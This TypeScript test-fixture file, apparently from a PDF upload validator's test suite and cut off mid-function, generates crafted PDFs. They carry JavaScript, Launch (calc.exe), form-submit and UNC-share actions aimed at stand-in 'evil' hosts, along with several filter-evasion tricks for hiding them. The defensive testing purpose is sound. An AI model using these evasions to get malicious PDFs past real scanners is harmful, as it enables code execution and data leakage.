import { createDeflate, deflateSync } from 'node:zlib';

/**
 * PDF armados para las pruebas del almacén (revisión del PR #284). Se generan en la prueba: no hay binarios en el
 * repositorio. Todos abren en pdf.js con la acción intacta; cada variante esconde el catálogo con
 * `/OpenAction << /S /JavaScript … >>` de una forma distinta dentro de un flujo de objetos comprimido.
 *
 * - `normal`: flujo de objetos con `/Type /ObjStm`.
 * - `objkey`: una clave extra cuyo nombre contiene `obj` en el diccionario del flujo.
 * - `cr`: la palabra `stream` seguida solo de CR.
 * - `notype`: el flujo de objetos sin `/Type /ObjStm` (pdf.js no lo exige).
 * - `predictor`: comprimido con el predictor PNG «Up» (`/DecodeParms << /Predictor 12 /Columns 8 >>`).
 */
export type PdfVariant = 'normal' | 'objkey' | 'cr' | 'notype' | 'predictor' | 'hexflate';
/** Las cuatro evasiones del revisor y la normal. */
export const PDF_VARIANTS: readonly PdfVariant[] = ['normal', 'objkey', 'cr', 'notype', 'predictor'];
/**
 * `hexflate`: el flujo de objetos con dos filtros encadenados (`[/ASCIIHexDecode /FlateDecode]`). El escaneo de bytes
 * no descomprime cadenas de filtros: solo la ve la revisión estructural con pdf.js.
 */

const CATALOG_WITH_JS = '<< /Type /Catalog /Pages 2 0 R /OpenAction << /S /JavaScript /JS (app.alert\\(1\\)) >> >>';
const CATALOG_PLAIN = '<< /Type /Catalog /Pages 2 0 R >>';

function pngUp(raw: Buffer, columns: number): Buffer {
  const rows = Math.ceil(raw.length / columns);
  const padded = Buffer.alloc(rows * columns, 0x20);
  raw.copy(padded);
  const out: Buffer[] = [];
  let prev = Buffer.alloc(columns);
  for (let r = 0; r < rows; r++) {
    const row = padded.subarray(r * columns, (r + 1) * columns);
    const filtered = Buffer.alloc(columns);
    for (let i = 0; i < columns; i++) filtered[i] = (row[i] - prev[i]) & 0xff;
    out.push(Buffer.from([2]), filtered);
    prev = row;
  }
  return Buffer.concat(out);
}

/** PDF 1.7 con tabla de referencias en flujo y el catálogo dentro de un flujo de objetos. */
export function objectStreamPdf(variant: PdfVariant, options: { active?: boolean } = {}): Buffer {
  const inner: Array<[number, string]> = [
    [1, options.active === false ? CATALOG_PLAIN : CATALOG_WITH_JS],
    [2, '<< /Type /Pages /Kids [3 0 R] /Count 1 >>'],
    [3, '<< /Type /Page /Parent 2 0 R /MediaBox [0 0 200 200] >>'],
  ];
  let header = '';
  let body = '';
  const offsets: number[] = [];
  for (const [, text] of inner) {
    offsets.push(body.length);
    body += `${text}\n`;
  }
  inner.forEach(([n], i) => {
    header += `${n} ${offsets[i]} `;
  });
  header += '\n';
  let raw: Buffer = Buffer.from(header + body, 'latin1');
  let decodeParms = '';
  if (variant === 'predictor') {
    raw = pngUp(raw, 8);
    decodeParms = ' /DecodeParms << /Predictor 12 /Columns 8 >>';
  }
  const deflated = deflateSync(raw);
  const packed = variant === 'hexflate' ? Buffer.from(`${deflated.toString('hex')}>`, 'latin1') : deflated;
  const filter = variant === 'hexflate' ? '[/ASCIIHexDecode /FlateDecode]' : '/FlateDecode';
  const first = Buffer.byteLength(header, 'latin1');
  const typePart = variant === 'notype' ? '' : '/Type /ObjStm ';
  const extra = variant === 'objkey' ? ' /Xobj true' : '';
  const keyword = variant === 'cr' ? 'stream\r' : 'stream\n';
  let pdf: Buffer = Buffer.from('%PDF-1.7\n%\xe2\xe3\xcf\xd3\n', 'latin1');
  const off4 = pdf.length;
  pdf = Buffer.concat([
    pdf,
    Buffer.from(`4 0 obj\n<< ${typePart}/N 3 /First ${first} /Length ${packed.length} /Filter ${filter}${decodeParms}${extra} >>\n${keyword}`, 'latin1'),
    packed,
    Buffer.from('\nendstream\nendobj\n', 'latin1'),
  ]);
  const off5 = pdf.length;
  const entry = (type: number, a: number, b: number) => {
    const e = Buffer.alloc(7);
    e[0] = type;
    e.writeUInt32BE(a, 1);
    e.writeUInt16BE(b, 5);
    return e;
  };
  const xref = Buffer.concat([entry(0, 0, 65535), entry(2, 4, 0), entry(2, 4, 1), entry(2, 4, 2), entry(1, off4, 0), entry(1, off5, 0)]);
  return Buffer.concat([
    pdf,
    Buffer.from(`5 0 obj\n<< /Type /XRef /Size 6 /W [1 4 2] /Root 1 0 R /Length ${xref.length} >>\nstream\n`, 'latin1'),
    xref,
    Buffer.from(`\nendstream\nendobj\nstartxref\n${off5}\n%%EOF\n`, 'latin1'),
  ]);
}

/** PDF clásico (tabla de referencias en texto) con los objetos dados; el 1 es el catálogo y el 2, las páginas. */
export function classicPdf(objects: string[]): Buffer {
  let pdf = '%PDF-1.4\n';
  const offsets: number[] = [];
  objects.forEach((text, i) => {
    offsets.push(Buffer.byteLength(pdf, 'latin1'));
    pdf += `${i + 1} 0 obj\n${text}\nendobj\n`;
  });
  const xrefAt = Buffer.byteLength(pdf, 'latin1');
  pdf += `xref\n0 ${objects.length + 1}\n0000000000 65535 f \n`;
  for (const off of offsets) pdf += `${String(off).padStart(10, '0')} 00000 n \n`;
  pdf += `trailer\n<< /Size ${objects.length + 1} /Root 1 0 R >>\nstartxref\n${xrefAt}\n%%EOF\n`;
  return Buffer.from(pdf, 'latin1');
}

/** Un PDF de una página sin nada activo. */
export const plainPdf = (): Buffer =>
  classicPdf([
    '<< /Type /Catalog /Pages 2 0 R >>',
    '<< /Type /Pages /Kids [3 0 R] /Count 1 >>',
    '<< /Type /Page /Parent 2 0 R /MediaBox [0 0 200 200] >>',
  ]);

/** Una página con una anotación de enlace cuya acción es la dada (`<< /S /Launch /F (cmd.exe) >>`, por ejemplo). */
export const pdfWithLinkAction = (action: string): Buffer =>
  classicPdf([
    '<< /Type /Catalog /Pages 2 0 R >>',
    '<< /Type /Pages /Kids [3 0 R] /Count 1 >>',
    '<< /Type /Page /Parent 2 0 R /MediaBox [0 0 200 200] /Annots [4 0 R] >>',
    `<< /Type /Annot /Subtype /Link /Rect [0 0 100 100] /A ${action} >>`,
  ]);

/** El archivo del revisor de H1: `stream\nendstream ` repetido sin ningún `obj`, del tamaño pedido. */
export function manyBareStreams(bytes: number): Buffer {
  const unit = 'stream\nendstream ';
  return Buffer.from(`%PDF-1.4\n${unit.repeat(Math.max(1, Math.floor(bytes / unit.length)))}`, 'latin1');
}

/** Un PDF con `count` objetos, cada uno con un flujo comprimido inocuo de unos `size` bytes de contenido. */
export function manyFlateStreams(count: number, size: number): Buffer {
  const parts: Buffer[] = [Buffer.from('%PDF-1.4\n', 'latin1')];
  const content = Buffer.from('BT /F1 12 Tf 10 10 Td (hola) Tj ET\n'.repeat(Math.ceil(size / 36)).slice(0, size), 'latin1');
  for (let i = 0; i < count; i++) {
    const packed = deflateSync(Buffer.concat([content, Buffer.from(String(i))]));
    parts.push(
      Buffer.from(`${i + 1} 0 obj\n<< /Length ${packed.length} /Filter /FlateDecode >>\nstream\n`, 'latin1'),
      packed,
      Buffer.from('\nendstream\nendobj\n', 'latin1'),
    );
  }
  parts.push(Buffer.from('trailer\n<< /Root 1 0 R >>\n%%EOF\n', 'latin1'));
  return Buffer.concat(parts);
}

/**
 * Segunda pasada del revisor del PR #284: cómo va guardado el flujo de objetos que lleva el catálogo.
 * - `flate`: `FlateDecode` común;
 * - `image`: con `/Subtype /Image` en el diccionario (pdf.js no mira `/Subtype` en un flujo de objetos);
 * - `comment`: un comentario entre `>>` y `stream` (pdf.js saltea los comentarios);
 * - `hexflate`: dos filtros encadenados (`[/ASCIIHexDecode /FlateDecode]`);
 * - `plain`: sin comprimir.
 */
export type ObjectStreamMode = 'flate' | 'image' | 'comment' | 'hexflate' | 'plain';
export const OBJECT_STREAM_MODES: readonly ObjectStreamMode[] = ['flate', 'image', 'comment', 'hexflate', 'plain'];

/** PDF 1.7 con todos los objetos dados dentro de un flujo de objetos (el 100) y tabla de referencias en flujo (el 101). */
export function objectStreamDocument(
  objs: Array<[number, string]>,
  mode: ObjectStreamMode = 'flate',
  /** Un objeto más cuya posición en el flujo apunta dentro de otro (donde empieza `marker`). */
  pointInto?: { num: number; marker: string },
): Buffer {
  let body = '';
  const placed: Array<[number, number]> = [];
  for (const [n, text] of objs) {
    placed.push([n, body.length]);
    body += `${text}\n`;
  }
  // pdf.js exige posiciones crecientes: el objeto que apunta adentro va justo después del que lo contiene.
  if (pointInto) placed.push([pointInto.num, body.indexOf(pointInto.marker)]);
  placed.sort((a, b) => a[1] - b[1]);
  objs = placed.map(([n]) => [n, '']);
  const header = `${placed.map(([n, offset]) => `${n} ${offset}`).join(' ')}\n`;
  const raw = Buffer.from(header + body, 'latin1');
  const first = Buffer.byteLength(header, 'latin1');
  const deflated = deflateSync(raw);
  let data: Buffer = deflated;
  let filter = '/Filter /FlateDecode';
  if (mode === 'hexflate') {
    data = Buffer.from(`${deflated.toString('hex')}>`, 'latin1');
    filter = '/Filter [/ASCIIHexDecode /FlateDecode]';
  } else if (mode === 'plain') {
    data = raw;
    filter = '';
  }
  const extra = mode === 'image' ? ' /Subtype /Image' : '';
  const separator = mode === 'comment' ? ' %c\n' : '\n';
  let pdf: Buffer = Buffer.from('%PDF-1.7\n%\xe2\xe3\xcf\xd3\n', 'latin1');
  const objectStreamAt = pdf.length;
  pdf = Buffer.concat([
    pdf,
    Buffer.from(`100 0 obj\n<< /Type /ObjStm /N ${objs.length} /First ${first} /Length ${data.length} ${filter}${extra} >>${separator}stream\n`, 'latin1'),
    data,
    Buffer.from('\nendstream\nendobj\n', 'latin1'),
  ]);
  const xrefAt = pdf.length;
  const max = Math.max(...objs.map(([n]) => n), 101);
  const entry = (type: number, a: number, b: number) => {
    const e = Buffer.alloc(7);
    e[0] = type;
    e.writeUInt32BE(a, 1);
    e.writeUInt16BE(b, 5);
    return e;
  };
  const entries: Buffer[] = [];
  for (let n = 0; n <= max; n++) {
    const index = objs.findIndex(([m]) => m === n);
    if (n === 0) entries.push(entry(0, 0, 65535));
    else if (index >= 0) entries.push(entry(2, 100, index));
    else if (n === 100) entries.push(entry(1, objectStreamAt, 0));
    else if (n === 101) entries.push(entry(1, xrefAt, 0));
    else entries.push(entry(0, 0, 0));
  }
  const xref = Buffer.concat(entries);
  return Buffer.concat([
    pdf,
    Buffer.from(`101 0 obj\n<< /Type /XRef /Size ${max + 1} /W [1 4 2] /Root 1 0 R /Length ${xref.length} >>\nstream\n`, 'latin1'),
    xref,
    Buffer.from(`\nendstream\nendobj\nstartxref\n${xrefAt}\n%%EOF\n`, 'latin1'),
  ]);
}

const pagesWith = (annots = '', pageExtra = ''): Array<[number, string]> => [
  [2, '<< /Type /Pages /Kids [3 0 R] /Count 1 >>'],
  [3, `<< /Type /Page /Parent 2 0 R /MediaBox [0 0 200 200]${annots ? ` /Annots [${annots}]` : ''}${pageExtra} >>`],
];

/**
 * Los casos de contenido activo de la segunda pasada del revisor (`harness2/gen.cjs`), más los propios: cada uno es la
 * lista de objetos de un documento. `expected` es la causa con que se rechaza.
 */
export const ACTIVE_CASES: Record<string, { objs: Array<[number, string]>; expected: 'actions' | 'attachments' | 'xfa' | 'unverifiable' }> = {
  js_openaction: { objs: [[1, '<< /Type /Catalog /Pages 2 0 R /OpenAction << /S /JavaScript /JS (app.alert\\(1\\)) >> >>'], ...pagesWith()], expected: 'actions' },
  launch_openaction: { objs: [[1, '<< /Type /Catalog /Pages 2 0 R /OpenAction << /S /Launch /F (calc.exe) >> >>'], ...pagesWith()], expected: 'actions' },
  gotor_openaction: { objs: [[1, '<< /Type /Catalog /Pages 2 0 R /OpenAction << /S /GoToR /F (\\\\\\\\evil\\\\share\\\\x.pdf) /D [0 /Fit] >> >>'], ...pagesWith()], expected: 'actions' },
  submit_openaction: { objs: [[1, '<< /Type /Catalog /Pages 2 0 R /OpenAction << /S /SubmitForm /F << /FS /URL /F (http://evil.example/x) >> >> >>'], ...pagesWith()], expected: 'actions' },
  uri_openaction: { objs: [[1, '<< /Type /Catalog /Pages 2 0 R /OpenAction << /S /URI /URI (http://evil.example/) >> >>'], ...pagesWith()], expected: 'actions' },
  named_openaction: { objs: [[1, '<< /Type /Catalog /Pages 2 0 R /OpenAction << /S /Named /N /Print >> >>'], ...pagesWith()], expected: 'actions' },
  page_aa_launch: { objs: [[1, '<< /Type /Catalog /Pages 2 0 R >>'], ...pagesWith('', ' /AA << /O << /S /Launch /F (calc.exe) >> >>')], expected: 'actions' },
  page_aa_uri: { objs: [[1, '<< /Type /Catalog /Pages 2 0 R >>'], ...pagesWith('', ' /AA << /O << /S /URI /URI (https://example.com/) >> >>')], expected: 'actions' },
  catalog_aa_js: { objs: [[1, '<< /Type /Catalog /Pages 2 0 R /AA << /WC << /S /JavaScript /JS (app.alert\\(2\\)) >> >> >>'], ...pagesWith()], expected: 'actions' },
  link_launch: { objs: [[1, '<< /Type /Catalog /Pages 2 0 R >>'], ...pagesWith('4 0 R'), [4, '<< /Type /Annot /Subtype /Link /Rect [0 0 100 100] /A << /S /Launch /F (calc.exe) >> >>']], expected: 'actions' },
  link_gotor: { objs: [[1, '<< /Type /Catalog /Pages 2 0 R >>'], ...pagesWith('4 0 R'), [4, '<< /Type /Annot /Subtype /Link /Rect [0 0 100 100] /A << /S /GoToR /F (other.pdf) /D [0 /Fit] >> >>']], expected: 'actions' },
  link_uri_file: { objs: [[1, '<< /Type /Catalog /Pages 2 0 R >>'], ...pagesWith('4 0 R'), [4, '<< /Type /Annot /Subtype /Link /Rect [0 0 100 100] /A << /S /URI /URI (file:///C:/Windows/calc.exe) >> >>']], expected: 'actions' },
  link_aa_uri: { objs: [[1, '<< /Type /Catalog /Pages 2 0 R >>'], ...pagesWith('4 0 R'), [4, '<< /Type /Annot /Subtype /Link /Rect [0 0 100 100] /AA << /E << /S /URI /URI (https://example.com/) >> >> >>']], expected: 'actions' },
  action_next_chain: { objs: [[1, '<< /Type /Catalog /Pages 2 0 R >>'], ...pagesWith('4 0 R'), [4, '<< /Type /Annot /Subtype /Link /Rect [0 0 100 100] /A << /S /GoTo /D [3 0 R /Fit] /Next << /S /Launch /F (calc.exe) >> >> >>']], expected: 'actions' },
  action_type_by_reference: { objs: [[1, '<< /Type /Catalog /Pages 2 0 R /OpenAction << /S 5 0 R /F (calc.exe) >> >>'], ...pagesWith(), [5, '/Launch']], expected: 'unverifiable' },
  widget_submit: { objs: [[1, '<< /Type /Catalog /Pages 2 0 R /AcroForm << /Fields [4 0 R] >> >>'], ...pagesWith('4 0 R'), [4, '<< /Type /Annot /Subtype /Widget /FT /Btn /Ff 65536 /T (b) /Rect [0 0 100 100] /A << /S /SubmitForm /F << /FS /URL /F (http://evil.example/x) >> >> >>']], expected: 'actions' },
  widget_js: { objs: [[1, '<< /Type /Catalog /Pages 2 0 R /AcroForm << /Fields [4 0 R] >> >>'], ...pagesWith('4 0 R'), [4, '<< /Type /Annot /Subtype /Widget /FT /Tx /T (t) /Rect [0 0 100 100] /AA << /K << /S /JavaScript /JS (1) >> >> >>']], expected: 'actions' },
  names_embedded: { objs: [[1, '<< /Type /Catalog /Pages 2 0 R /Names << /EmbeddedFiles << /Names [(a.exe) 4 0 R] >> >> >>'], ...pagesWith(), [4, '<< /Type /Filespec /F (a.exe) /EF << /F 5 0 R >> >>']], expected: 'attachments' },
  names_js: { objs: [[1, '<< /Type /Catalog /Pages 2 0 R /Names << /JavaScript << /Names [(x) << /S /JavaScript /JS (app.alert\\(3\\)) >>] >> >> >>'], ...pagesWith()], expected: 'actions' },
  xfa: { objs: [[1, '<< /Type /Catalog /Pages 2 0 R /AcroForm << /Fields [] /XFA [(template) 4 0 R] >> >>'], ...pagesWith(), [4, '<< /Length 0 >>']], expected: 'xfa' },
  fileattach_annot: { objs: [[1, '<< /Type /Catalog /Pages 2 0 R >>'], ...pagesWith('4 0 R'), [4, '<< /Type /Annot /Subtype /FileAttachment /Rect [0 0 10 10] /FS << /Type /Filespec /F (a.txt) >> >>']], expected: 'attachments' },
  escaped_names: { objs: [[1, '<< /Type /Catalog /Pages 2 0 R /OpenAction << /S /Lau#6Ech /F (calc.exe) >> >>'], ...pagesWith()], expected: 'actions' },
};

/** Documentos sin nada activo que tienen que pasar: destinos internos, enlaces web y estructura etiquetada. */
export const INERT_CASES: Record<string, Array<[number, string]>> = {
  plain: [[1, '<< /Type /Catalog /Pages 2 0 R >>'], ...pagesWith()],
  goto_openaction: [[1, '<< /Type /Catalog /Pages 2 0 R /OpenAction << /S /GoTo /D [3 0 R /Fit] >> >>'], ...pagesWith()],
  dest_openaction: [[1, '<< /Type /Catalog /Pages 2 0 R /OpenAction [3 0 R /Fit] >>'], ...pagesWith()],
  link_https: [[1, '<< /Type /Catalog /Pages 2 0 R >>'], ...pagesWith('4 0 R'), [4, '<< /Type /Annot /Subtype /Link /Rect [0 0 100 100] /A << /S /URI /URI (https://www.example.com/recibo) >> >>']],
  link_goto: [[1, '<< /Type /Catalog /Pages 2 0 R >>'], ...pagesWith('4 0 R'), [4, '<< /Type /Annot /Subtype /Link /Rect [0 0 100 100] /A << /S /GoTo /D [3 0 R /Fit] >> >>']],
  tagged: [[1, '<< /Type /Catalog /Pages 2 0 R /StructTreeRoot 5 0 R /MarkInfo << /Marked true >> >>'], ...pagesWith('', ' /Group << /S /Transparency /CS /DeviceRGB >>'), [5, '<< /Type /StructTreeRoot /K [6 0 R] >>'], [6, '<< /Type /StructElem /S /P /Title (texto con /JavaScript y /Launch escritos) >>']],
};

/**
 * Lugares donde el analizador no lee objetos y pdf.js sí puede: los datos de un flujo, un comentario y un texto
 * literal. pdf.js llega ahí reparando el archivo (busca `N G obj` en todo el texto, y gana el último) o porque una
 * posición de la tabla o de `startxref` apunta ahí. El catálogo escondido trae un `Launch` escrito con escapes, que ni
 * la barrera barata ni pdf.js ven.
 */
export type HiddenObjectPlace = 'stream-repair' | 'comment-repair' | 'string-repair' | 'xref-into-stream' | 'startxref-into-stream' | 'trailer-in-stream';
export const HIDDEN_OBJECT_PLACES: readonly HiddenObjectPlace[] = [
  'stream-repair',
  'comment-repair',
  'string-repair',
  'xref-into-stream',
  'startxref-into-stream',
  'trailer-in-stream',
];

const HIDDEN_CATALOG = '<< /Type /Catalog /Pages 2 0 R /OpenAction << /S /Lau#6Ech /F (calc.exe) >> >>';
const DECOY = ['<< /Type /Catalog /Pages 2 0 R >>', '<< /Type /Pages /Kids [3 0 R] /Count 1 >>', '<< /Type /Page /Parent 2 0 R /MediaBox [0 0 200 200] >>'];

export function hiddenObjectPdf(place: HiddenObjectPlace): Buffer {
  const hidden = `1 0 obj\n${HIDDEN_CATALOG}\nendobj\n`;
  // Con un comentario entre el número de generación y `obj`: la búsqueda de la reparación no lo ve, el lector sí.
  const commented = `1 0%c\nobj\n${HIDDEN_CATALOG}\nendobj\n`;
  const objects = [...DECOY];
  let extra = '';
  if (place === 'stream-repair') objects.push(`<< /Length ${hidden.length} >>\nstream\n${hidden}endstream`);
  else if (place === 'trailer-in-stream') {
    const data = `${hidden}trailer\n<< /Size 5 /Root 1 0 R >>\n`;
    objects.push(`<< /Length ${data.length} >>\nstream\n${data}endstream`);
  } else if (place === 'comment-repair') extra = `%x ${hidden.replace(/\n/g, ' ')}\n`;
  else if (place === 'string-repair') objects.push(`<< /Title (\n${hidden.replace(/[()]/g, '')}) >>`);
  else objects.push(`<< /Length ${commented.length} >>\nstream\n${commented}endstream`);
  let pdf = '%PDF-1.7\n';
  const offsets: number[] = [];
  objects.forEach((text, i) => {
    offsets.push(pdf.length);
    pdf += `${i + 1} 0 obj\n${text}\nendobj\n`;
  });
  pdf += extra;
  if (place === 'xref-into-stream') offsets[0] = pdf.indexOf('1 0%c');
  const xrefAt = pdf.length;
  pdf += `xref\n0 ${objects.length + 1}\n0000000000 65535 f \n${offsets.map((o) => `${String(o).padStart(10, '0')} 00000 n \n`).join('')}`;
  let startxref = xrefAt;
  if (place === 'startxref-into-stream') startxref = pdf.indexOf('1 0%c');
  else if (place.endsWith('-repair') || place === 'trailer-in-stream') startxref = 999_999;
  pdf += `trailer\n<< /Size ${objects.length + 1} /Root 1 0 R >>\nstartxref\n${startxref}\n%%EOF\n`;
  return Buffer.from(pdf, 'latin1');
}

/**
 * El generador de la tercera pasada del revisor: objetos sueltos en texto y un flujo de objetos (el 20) cuyo contenido
 * descomprimido es `content` (cabecera más cuerpo, tal como lo lee pdf.js), con tabla en flujo de referencias (el 29).
 * `predictorByReference` comprime con un predictor PNG de filas tipo 0 cuyo `/DecodeParms` es el objeto 21.
 */
export function reviewerObjectStreamPdf(options: {
  top: Array<[number, string]>;
  content: string;
  first: number;
  n: number;
  entries: Array<[number, number]>;
  predictorByReference?: boolean;
  columns?: number;
}): Buffer {
  const { content, first, n, entries, columns = 4 } = options;
  let top = options.top;
  const raw = Buffer.from(content, 'latin1');
  let data: Buffer;
  let dictExtra = '';
  if (options.predictorByReference) {
    const rows: Buffer[] = [];
    for (let i = 0; i < raw.length; i += columns) {
      const chunk = Buffer.alloc(columns, 0x20);
      raw.copy(chunk, 0, i, Math.min(raw.length, i + columns));
      rows.push(Buffer.from([0]), chunk);
    }
    data = deflateSync(Buffer.concat(rows));
    dictExtra = ' /DecodeParms 21 0 R';
    top = [...top, [21, `<< /Predictor 12 /Columns ${columns} >>`]];
  } else {
    data = deflateSync(raw);
  }
  let pdf = '%PDF-1.7\n%\xe2\xe3\xcf\xd3\n';
  const offsets: Record<number, number> = {};
  for (const [num, body] of top) {
    offsets[num] = pdf.length;
    pdf += `${num} 0 obj\n${body}\nendobj\n`;
  }
  let buf = Buffer.from(pdf, 'latin1');
  offsets[20] = buf.length;
  buf = Buffer.concat([
    buf,
    Buffer.from(`20 0 obj\n<< /Type /ObjStm /N ${n} /First ${first} /Filter /FlateDecode${dictExtra} /Length ${data.length} >>\nstream\n`, 'latin1'),
    data,
    Buffer.from('\nendstream\nendobj\n', 'latin1'),
  ]);
  const xrefAt = buf.length;
  const size = 30;
  const entry = (type: number, a: number, b: number) => {
    const e = Buffer.alloc(7);
    e[0] = type;
    e.writeUInt32BE(a, 1);
    e.writeUInt16BE(b, 5);
    return e;
  };
  const rows: Buffer[] = [];
  for (let i = 0; i < size; i++) {
    const inStream = entries.find(([num]) => num === i);
    if (i === 0) rows.push(entry(0, 0, 65535));
    else if (inStream) rows.push(entry(2, 20, inStream[1]));
    else if (i === 29) rows.push(entry(1, xrefAt, 0));
    else if (offsets[i] !== undefined) rows.push(entry(1, offsets[i], 0));
    else rows.push(entry(0, 0, 0));
  }
  const xref = Buffer.concat(rows);
  return Buffer.concat([
    buf,
    Buffer.from(`29 0 obj\n<< /Type /XRef /Size ${size} /W [1 4 2] /Root 1 0 R /Length ${xref.length} >>\nstream\n`, 'latin1'),
    xref,
    Buffer.from(`\nendstream\nendobj\nstartxref\n${xrefAt}\n%%EOF\n`, 'latin1'),
  ]);
}

const REVIEWER_PAGES: Array<[number, string]> = [
  [2, '<< /Type /Pages /Kids [3 0 R] /Count 1 >>'],
  [3, '<< /Type /Page /Parent 2 0 R /MediaBox [0 0 200 200] >>'],
];
const REVIEWER_LINK_PAGES = (action: string): Array<[number, string]> => [
  [1, '<< /Type /Catalog /Pages 2 0 R >>'],
  [2, '<< /Type /Pages /Kids [3 0 R] /Count 1 >>'],
  [3, '<< /Type /Page /Parent 2 0 R /MediaBox [0 0 200 200] /Annots [6 0 R] >>'],
  [6, `<< /Type /Annot /Subtype /Link /Rect [0 0 50 50] /A ${action} >>`],
];
export const REVIEWER_PAYLOADS = {
  js: '<< /S /JavaScript /JS (app.alert\\(1\\)) >>',
  launch: '<< /S /Launch /F (calc.exe) >>',
  /** Un enlace con una acción `Named`: pdf.js no la informa, así que solo la comparación la puede ver escondida. */
  namedLink: '<< /Type /Annot /Subtype /Link /Rect [0 0 50 50] /A << /S /Named /N /NextPage >> >>',
} as const;
export type ReviewerPayload = keyof typeof REVIEWER_PAYLOADS;
/** Dónde se usa el objeto escondido: como `/OpenAction` del catálogo, como `/A` de un enlace o como anotación. */
export type ReviewerTrigger = 'openaction' | 'link' | 'annots';

function reviewerTop(trigger: ReviewerTrigger): Array<[number, string]> {
  if (trigger === 'openaction') return [[1, '<< /Type /Catalog /Pages 2 0 R /OpenAction 5 0 R >>'], ...REVIEWER_PAGES];
  if (trigger === 'link') return REVIEWER_LINK_PAGES('5 0 R');
  return [
    [1, '<< /Type /Catalog /Pages 2 0 R >>'],
    [2, '<< /Type /Pages /Kids [3 0 R] /Count 1 >>'],
    [3, '<< /Type /Page /Parent 2 0 R /MediaBox [0 0 200 200] /Annots [5 0 R] >>'],
  ];
}

/** T1: la cabecera `4 0 %5 0\n5 K` hace que pdf.js lea el objeto 5 desde dentro de un texto del objeto 4. */
export function headerCommentPdf(payload: ReviewerPayload, trigger: ReviewerTrigger): Buffer {
  const body = `(xx ${REVIEWER_PAYLOADS[payload]} 1 2 3 )`;
  const header = `4 0 %5 0\n5 ${body.indexOf('<<')}\n`;
  return reviewerObjectStreamPdf({ top: reviewerTop(trigger), content: header + body, first: header.length, n: 2, entries: [[4, 0], [5, 1]] });
}

/** T2: el flujo de objetos con un predictor cuyo `/DecodeParms` es una referencia. */
export function decodeParmsByReferencePdf(payload: ReviewerPayload, trigger: ReviewerTrigger, columns = 4): Buffer {
  return reviewerObjectStreamPdf({
    top: reviewerTop(trigger),
    content: `5 0 ${REVIEWER_PAYLOADS[payload]}`,
    first: 4,
    n: 1,
    entries: [[5, 0]],
    predictorByReference: true,
    columns,
  });
}

/** Un objeto del flujo de objetos (el 5) usado como `/OpenAction`. */
export function hiddenActionPdf(action: string): Buffer {
  return reviewerObjectStreamPdf({ top: reviewerTop('openaction'), content: `5 0 ${action}`, first: 4, n: 1, entries: [[5, 0]] });
}

/** Un enlace con la acción dada en línea y un flujo de objetos inocuo. */
export function linkActionPdf(action: string): Buffer {
  return reviewerObjectStreamPdf({ top: REVIEWER_LINK_PAGES(action), content: '9 0 << >>', first: 4, n: 1, entries: [[9, 0]] });
}

/**
 * PDF legítimos generados en la prueba para la comparación con pdf.js: documentos de texto (varias páginas, contenido
 * comprimido, fuente estándar, enlaces web y `/Info`) y escaneos (una imagen JPEG por página), armados como los arman
 * los generadores comunes. Los de pdfmake y los reales se prueban con el build (docs/calidad, CP-3425).
 */
export async function legitimatePdfs(): Promise<Array<[string, Buffer]>> {
  const sharp = require('sharp') as typeof import('sharp');
  const text = (pages: number) => textDocumentPdf(pages);
  const jpeg = await sharp({ create: { width: 300, height: 420, channels: 3, background: { r: 230, g: 230, b: 230 } } }).jpeg().toBuffer();
  const scanned = (pages: number) => {
    const objects = ['<< /Type /Catalog /Pages 2 0 R >>', `<< /Type /Pages /Kids [${Array.from({ length: pages }, (_, i) => `${3 + i * 3} 0 R`).join(' ')}] /Count ${pages} >>`];
    const parts: Buffer[] = [];
    let pdf = Buffer.from('%PDF-1.7\n', 'latin1');
    const offsets: number[] = [];
    const add = (body: Buffer | string) => {
      offsets.push(pdf.length);
      pdf = Buffer.concat([pdf, Buffer.from(`${offsets.length} 0 obj\n`, 'latin1'), Buffer.isBuffer(body) ? body : Buffer.from(body, 'latin1'), Buffer.from('\nendobj\n', 'latin1')]);
    };
    for (const o of objects) add(o);
    for (let i = 0; i < pages; i++) {
      const page = 3 + i * 3;
      const draw = 'q 595 0 0 842 0 0 cm /Im0 Do Q';
      add(`<< /Type /Page /Parent 2 0 R /MediaBox [0 0 595 842] /Resources << /XObject << /Im0 ${page + 1} 0 R >> >> /Contents ${page + 2} 0 R >>`);
      add(Buffer.concat([Buffer.from(`<< /Type /XObject /Subtype /Image /Width 300 /Height 420 /ColorSpace /DeviceRGB /BitsPerComponent 8 /Filter /DCTDecode /Length ${jpeg.length} >>\nstream\n`, 'latin1'), jpeg, Buffer.from('\nendstream', 'latin1')]));
      add(`<< /Length ${draw.length} >>\nstream\n${draw}\nendstream`);
    }
    parts.push(pdf);
    const xrefAt = pdf.length;
    const table = `xref\n0 ${offsets.length + 1}\n0000000000 65535 f \n${offsets.map((o) => `${String(o).padStart(10, '0')} 00000 n \n`).join('')}`;
    parts.push(Buffer.from(`${table}trailer\n<< /Size ${offsets.length + 1} /Root 1 0 R >>\nstartxref\n${xrefAt}\n%%EOF\n`, 'latin1'));
    return Buffer.concat(parts);
  };
  return [
    ['texto de 1 página', text(1)],
    ['texto de 12 páginas con enlaces', text(12)],
    ['escaneo de 2 páginas', scanned(2)],
    ['escaneo de 10 páginas', scanned(10)],
    ['una página común', plainPdf()],
    ['tabla corrida unos bytes', shiftedXrefPdf()],
    ...Object.entries(INERT_CASES).flatMap(([name, objs]) => OBJECT_STREAM_MODES.map((mode): [string, Buffer] => [`${name} (${mode})`, objectStreamDocument(objs, mode)])),
    ...PDF_VARIANTS.map((variant): [string, Buffer] => [`variante ${variant} sin acción`, objectStreamPdf(variant, { active: false })]),
  ];
}

/** Un documento de texto de `pages` páginas con contenido comprimido, fuente estándar, un enlace https por página e `/Info`. */
export function textDocumentPdf(pages: number): Buffer {
  const objects: Buffer[] = [];
  const add = (body: string | Buffer): number => {
    objects.push(Buffer.isBuffer(body) ? body : Buffer.from(body, 'latin1'));
    return objects.length;
  };
  const catalog = add('');
  const pagesRef = add('');
  const font = add('<< /Type /Font /Subtype /Type1 /BaseFont /Helvetica /Encoding /WinAnsiEncoding >>');
  const info = add('<< /Producer (prueba) /Title (Contrato de locaci\\363n) /CreationDate (D:20261130120000Z) >>');
  const kids: number[] = [];
  for (let i = 0; i < pages; i++) {
    const draw = deflateSync(Buffer.from(`BT /F1 12 Tf 72 720 Td (Cl\\341usula ${i + 1}: texto del contrato.) Tj ET`, 'latin1'));
    const content = add(Buffer.concat([Buffer.from(`<< /Length ${draw.length} /Filter /FlateDecode >>\nstream\n`, 'latin1'), draw, Buffer.from('\nendstream', 'latin1')]));
